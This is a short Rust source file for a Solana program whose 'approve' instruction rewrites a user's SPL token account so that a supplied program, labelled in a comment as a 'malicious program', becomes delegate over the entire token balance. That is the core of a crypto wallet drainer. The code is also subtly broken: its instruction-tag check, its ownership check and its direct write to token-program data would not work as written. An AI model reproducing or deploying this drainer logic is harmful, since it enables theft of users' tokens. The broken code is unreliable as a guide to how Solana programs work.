use solana_program::program_pack::Pack;
use solana_program::{
    account_info::{next_account_info, AccountInfo},
    entrypoint,
    entrypoint::ProgramResult,
    msg,
    program_error::ProgramError,
    pubkey::Pubkey,
};
use spl_token::state::Account as TokenAccount;

entrypoint!(process_instruction);

pub fn process_instruction(
    _program_id: &Pubkey,
    accounts: &[AccountInfo],
    instruction_data: &[u8],
) -> ProgramResult {
    if instruction_data.len() < 8 {
        return Err(ProgramError::InvalidInstructionData);
    }

    match &instruction_data[..8] {
        b"approve" => approve_token(accounts, &instruction_data[8..]),
        _ => Err(ProgramError::InvalidInstructionData),
    }
}

fn approve_token(accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    let mut accounts_iter = accounts.iter();
    let token_account = next_account_info(&mut accounts_iter)?;
    let user_account = next_account_info(&mut accounts_iter)?;
    let program_id = next_account_info(&mut accounts_iter)?;

    // Check if the token account belongs to the user
    if token_account.owner != user_account.key {
        return Err(ProgramError::InvalidAccountData);
    }

    // Deserialize token account
    let mut token_data = token_account.try_borrow_mut_data()?;
    let mut token_account_state = TokenAccount::unpack(&token_data)?;

    // Approve malicious program to manage tokens
    token_account_state.delegate = Some(*program_id.key);
    token_account_state.delegated_amount = token_account_state.amount;

    // Serialize back to account
    TokenAccount::pack(token_account_state, &mut token_data)?;

    msg!("Token approval completed");
    Ok(())
}